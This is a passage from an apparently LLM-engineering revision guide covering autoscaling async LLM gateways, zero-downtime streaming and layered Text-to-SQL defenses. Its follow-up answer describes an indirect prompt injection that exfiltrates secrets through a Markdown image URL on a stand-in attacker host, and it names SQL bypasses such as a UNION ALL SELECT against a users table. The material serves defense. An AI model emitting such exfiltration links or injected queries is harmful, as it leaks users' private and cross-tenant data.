**3. Failure Mode / Condition:** Using Kubernetes CPU-based HPA for async LLM gateways—pods sit at ~5% CPU while 500 open streams saturate memory and connection pools; autoscale on concurrent active requests or queue depth (KEDA).

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-040` / `#Q-291`):** How do you stop rolling deployments from dropping active 30-second SSE streams? → Fail readiness probes immediately on `SIGTERM` and set `terminationGracePeriodSeconds` longer than max stream duration.

**5. Canonical Reference:** [§7.10 RAG Debugging & §11.4 Zero-Downtime Streaming](../09-rag/10-debugging-latency-cost-and-monitoring.md#debugging-latency-cost-and-monitoring) · [Assessed Bank Question #Q-293](../13-deployment-azure/revision.md#q-293)

Block 4 · Production Failure Scenarios (10m)

## 30. Scenario 5: Why is regex keyword filtering or string-appending `WHERE tenant_id = ...` insufficient for Text-to-SQL security, and how do you layer defenses?

🎯 **Assessed Bank Question ([Q-241](../10-agents/revision.md#q-241)):** Why is regex keyword filtering or string-appending WHERE tenant_id = ... insufficient for Text-to-SQL security?

**1. Spoken Answer (~30–45 sec):** Prompts, regex keyword blacklists (`if 'DROP' in sql`), and string-appended outer `WHERE tenant_id = ...` clauses are easily bypassed by CTEs, subqueries, `UNION` clauses, comments, stacked statements, or dangerous system functions (`pg_read_file`, `pg_sleep`). Enforce five deterministic defense layers: (1) resolve `tenant_id` and roles from the verified JWT in server code, never from prompt text; (2) parse generated SQL into an AST with `sqlglot` to verify a single `SELECT`, inspect every `exp.Table` node across all subqueries/CTEs/unions against an allowlist, block dangerous functions, and enforce a bounded `LIMIT`; (3) execute inside a `READ ONLY` transaction with a 3-second `statement_timeout` under a non-bypass DB role; (4) enforce PostgreSQL `ENABLE` + `FORCE ROW LEVEL SECURITY` policies bound to `set_config('app.current_tenant_id', $1, true)`; and (5) pre-filter vector search by mandatory tenant namespaces.

**2. Concrete Example:** Inspecting `parsed.find_all(exp.Table)` in `sqlglot` catches unauthorized tables hidden inside `WITH` CTEs, `UNION ALL` branches, or correlated subqueries that regexes and outer `WHERE` strings miss.

**3. Failure Mode / Condition:** Thinking that injecting `WHERE tenant_id = :id` at the end of a query string is safe—a model-generated `UNION ALL SELECT * FROM users` or subquery still leaks cross-tenant data unless RLS and AST validation are active.

**4. Likely Follow-Up:** **Ungraded Follow-up (`#Q-224` / `#Q-263`):** How can an indirect prompt injection exfiltrate data even when no outbound tool is called? → By rendering a Markdown image `![x](https://evil.example/leak?q=secret)` in the chat UI; block this with strict CSP (`img-src 'self'`) and output sanitization.

**5. Canonical Reference:** [§6.26 Guardrails, §8.11 Text-to-SQL & §10.6 RLS](../10-agents/11-text-to-sql-and-sandboxed-code-execution-agents.md#text-to-sql-and-sandboxed-code-execution-agents) · [Assessed Bank Question #Q-241](../10-agents/revision.md#q-241)

### 🎯 Block 4 Dynamic Weak-Topic Review Queue (0 items marked Hesitant or Cannot answer)

No questions are currently marked **Hesitant** or **Cannot answer**. As you rate prompts above or in the 328-question bank below, your weak items will appear here automatically for final 10-minute review.

**🎴 Reference Question Bank (328 Questions) — Active Recall & Self-Rating Controls:** Question-first recall is enabled by default (all answers start hidden); reveal individual items via button/Enter/Space without altering neighboring items, and filter by rating.

## Python and Backend Rapid Revision

These are answer cues, not full explanations. [Python](../01-python/README.md) · [Backend](../02-backend-fastapi/README.md)
